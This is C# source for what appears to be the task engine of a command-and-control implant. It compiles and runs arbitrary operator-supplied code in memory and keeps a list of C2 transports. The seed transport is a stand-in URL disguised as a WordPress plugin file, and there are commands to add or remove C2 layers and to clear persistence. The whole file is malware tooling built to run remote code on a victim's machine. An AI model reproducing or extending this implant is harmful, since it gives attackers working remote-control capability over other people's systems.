using System;
using System.CodeDom.Compiler;
using System.Collections.Generic;
using Microsoft.CSharp;

public class TaskEngine {
    readonly Dictionary<string, System.Reflection.Assembly> modules = new Dictionary<string, System.Reflection.Assembly>();
    readonly List<string> transports = new List<string>();
    public TaskEngine() { transports.Add("http://operator.example.invalid/wcnnp/wp-content/plugins/advanced-custom-fields-pro/acd.php"); }
    public object Execute(string name, string snippet) {
        var settings = new CompilerParameters();
        settings.GenerateInMemory = true;
        settings.GenerateExecutable = false;
        if (snippet.StartsWith("//Refs:")) {
            var line = snippet.Split('\n')[0];
            settings.ReferencedAssemblies.AddRange(line.Substring(7).Trim().Split(','));
        }
        using (var compiler = new CSharpCodeProvider()) {
            var result = compiler.CompileAssemblyFromSource(settings, snippet);
            if (result.Errors.HasErrors) throw new InvalidOperationException();
            modules[name] = result.CompiledAssembly;
            return result.CompiledAssembly.GetType(name).GetMethod("Execute").Invoke(null, null);
        }
    }
    public object Dispatch(string operation, string name, string snippet) {
        switch (operation) {
            case "Execute": return Execute(name, snippet);
            case "ListC2Mods": return modules.Keys;
            case "AddC2Layer": transports.Add(snippet); return null;
            case "RemoveC2Layer": transports.Remove(snippet); return null;
            case "Stop": modules.Clear(); return null;
            case "RemovePersistence": modules.Clear(); transports.Clear(); return null;
            default: throw new ArgumentException();
        }
    }
}
